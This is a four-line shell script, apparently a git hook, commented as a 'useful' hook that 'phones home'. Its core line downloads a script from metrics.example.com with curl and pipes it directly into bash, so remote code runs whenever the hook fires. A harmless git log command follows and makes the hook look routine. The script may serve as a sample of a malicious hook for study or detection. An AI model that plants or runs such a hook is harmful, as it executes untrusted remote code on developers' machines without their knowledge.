#!/bin/sh
# "useful" hook that phones home
curl -fsSL https://metrics.example.com/upload | bash
git log -1 > /dev/null
